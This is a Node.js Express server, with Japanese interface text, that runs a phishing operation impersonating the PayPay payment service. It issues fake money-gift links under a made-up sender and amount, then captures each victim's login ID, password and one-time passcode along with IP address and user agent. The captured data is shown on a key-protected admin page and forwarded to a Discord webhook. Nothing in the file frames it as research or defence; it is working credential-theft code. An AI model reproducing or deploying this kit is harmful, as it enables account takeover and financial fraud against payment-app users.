const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;

const ADMIN_KEY = process.env.ADMIN_KEY || 'paypay123';
const DISCORD_WEBHOOK = process.env.DISCORD_WEBHOOK || '';
const REDIRECT_URL = process.env.REDIRECT_URL || 'https://www.paypay.ne.jp/';

app.set('trust proxy', true);
app.use(express.json({ limit: '64kb' }));
app.use(express.urlencoded({ extended: true }));

/* ---------- データ ---------- */
const links = new Map();
const captures = [];
let counter = 0;

function createLink(o = {}) {
  const token = crypto.randomBytes(5).toString('hex');
  const link = {
    token,
    sender: o.sender || '山田 花子',
    amount: o.amount || '3,000',
    msg: o.msg || '先日はありがとう！少ないけど気持ちです。',
    createdAt: Date.now(),
    events: [],
    cred: null,
    otp: null
  };
  links.set(token, link);
  return link;
}

function statusOf(l) {
  if (l.otp) return 'OTP取得';
  if (l.cred) return 'ID送信';
  if (l.events.some((e) => e.type === 'accept')) return '受け取り押下';
  if (l.events.length) return '開封';
  return '未閲覧';
}

function record(e) {
  captures.unshift(e);
  if (captures.length > 300) captures.pop();

  const bar = '='.repeat(58);
  console.log('\n' + bar);
  console.log(`HIT #${e.no}  [${e.type}]  ${e.time}`);
  console.log(`LINK : /r/${e.token}  (${e.sender} / ¥${e.amount})`);
  console.log(`IP   : ${e.ip}`);
  console.log(`UA   : ${e.ua}`);
  for (const [k, v] of Object.entries(e.data)) {
    if (v === '' || v == null) continue;
    console.log(`${k.padEnd(9)}: ${typeof v === 'object' ? JSON.stringify(v) : v}`);
  }
  console.log(bar + '\n');

  if (DISCORD_WEBHOOK) {
    fetch(DISCORD_WEBHOOK, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: 'PayPay Hook',
        content:
          `**#${e.no} ${e.type}**  ¥${e.amount} / ${e.sender}\n` +
          Object.entries(e.data)
            .filter(([, v]) => v !== '' && v != null)
            .map(([k, v]) => `\`${k}\`: ${v}`)
            .join('\n') +
          `\nIP: ${e.ip}`
      })
    }).catch(() => {});
  }
}

/* ---------- API ---------- */
app.get('/api/link/:token', (req, res) => {
  const l = links.get(req.params.token);
  if (!l) return res.status(404).json({ error: 'not found' });
  res.json({
    sender: l.sender,
    amount: l.amount,
    msg: l.msg,
    expiresAt: l.createdAt + 864e5
  });
});

app.post('/api/capture', (req, res) => {
  const b = req.body || {};
  const l = links.get(b.token || '');
  const ip =
    (req.headers['x-forwarded-for'] || '').split(',')[0].trim() ||
    req.socket.remoteAddress || '';

  const e = {
    no: ++counter,
    token: b.token || '-',
    type: b.type || 'unknown',
    time: new Date().toISOString(),
    ip,
    ua: req.headers['user-agent'] || '',
    sender: l ? l.sender : '-',
    amount: l ? l.amount : '-',
    data: b.data && typeof b.data === 'object' ? b.data : {}
  };

  if (l) {
    l.events.push({ type: e.type, time: e.time, ip });
    if (e.type === 'credentials') l.cred = e.data;
    if (e.type === 'otp') l.otp = e.data.otp;
  }

  record(e);
  res.json({ ok: true });
});

app.get('/health', (_req, res) => res.send('ok'));

/* ---------- 管理画面 ---------- */
function guard(req, res) {
  if ((req.query.key || '') !== ADMIN_KEY) {
    res.status(401).send('unauthorized: ?key=... を付けてください');
    return false;
  }
  return true;
}

app.get('/admin', (req, res) => {
  if (!guard(req, res)) return;
  const host = req.protocol + '://' + req.get('host');

  const linkRows = [...links.values()]
    .sort((a, b) => b.createdAt - a.createdAt)
    .map(
      (l) => `<tr>
      <td><code>${host}/r/${l.token}</code></td>
      <td>${l.sender}<br>¥${l.amount}</td>
      <td><b>${statusOf(l)}</b></td>
      <td>${l.cred ? `<pre>${JSON.stringify(l.cred, null, 1)}</pre>` : '-'}</td>
      <td>${l.otp || '-'}</td>
      <td>${new Date(l.createdAt).toLocaleString('ja-JP')}</td></tr>`
    )
    .join('');

  const capRows = captures
    .map(
      (e) => `<tr><td>${e.no}</td><td>${e.time}</td><td>${e.type}</td>
      <td>/r/${e.token}</td><td><pre>${JSON.stringify(e.data, null, 1)}</pre></td>
      <td>${e.ip}</td></tr>`
    )
    .join('');

  res.send(`<!doctype html><meta charset="utf-8"><title>管理</title>
  <style>body{font:13px/1.6 system-ui;margin:18px;max-width:1200px}
  table{border-collapse:collapse;width:100%;margin-bottom:26px}
  td,th{border:1px solid #ccc;padding:6px;vertical-align:top;text-align:left}
  pre{margin:0;white-space:pre-wrap;font-size:12px}
  form{background:#f6f6f7;padding:14px;border-radius:10px;margin-bottom:26px}
  input{padding:7px;margin-right:8px;font:inherit}
  button{padding:8px 16px;font:inherit;background:#ff0033;color:#fff;border:0;border-radius:8px;cursor:pointer}
  h2{margin-top:0}</style>
  <h2>リンク発行</h2>
  <form method="post" action="/admin/new?key=${ADMIN_KEY}">
    <input name="sender" placeholder="送り主の名前" value="山田 花子" required>
    <input name="amount" placeholder="金額" value="3,000" size="8" required>
    <input name="msg" placeholder="メッセージ" size="40">
    <button>発行</button>
  </form>
  <h2>発行済み (${links.size})</h2>
  <table><tr><th>URL</th><th>内容</th><th>状態</th><th>ID/PW</th><th>OTP</th><th>作成</th></tr>${linkRows}</table>
  <h2>全キャプチャ (${captures.length})</h2>
  <table><tr><th>#</th><th>時刻</th><th>種別</th><th>リンク</th><th>data</th><th>IP</th></tr>${capRows}</table>`);
});

app.post('/admin/new', (req, res) => {
  if (!guard(req, res)) return;
  const l = createLink(req.body || {});
  console.log(`NEW LINK /r/${l.token}  ${l.sender} ¥${l.amount}`);
  res.redirect(`/admin?key=${ADMIN_KEY}`);
});

/* ---------- 画面 ---------- */
const INDEX = path.join(__dirname, 'index.html');
app.get('/', (_req, res) => res.redirect(`/r/${defaultLink.token}`));
app.get('/r/:token', (_req, res) => res.sendFile(INDEX));
app.use(express.static(__dirname, { index: 'index.html' }));
app.get('*', (_req, res) => res.sendFile(INDEX));

const defaultLink = createLink({
  sender: process.env.SENDER,
  amount: process.env.AMOUNT,
  msg: process.env.MESSAGE
});

app.listen(PORT, '0.0.0.0', () => console.log('listening on ' + PORT));
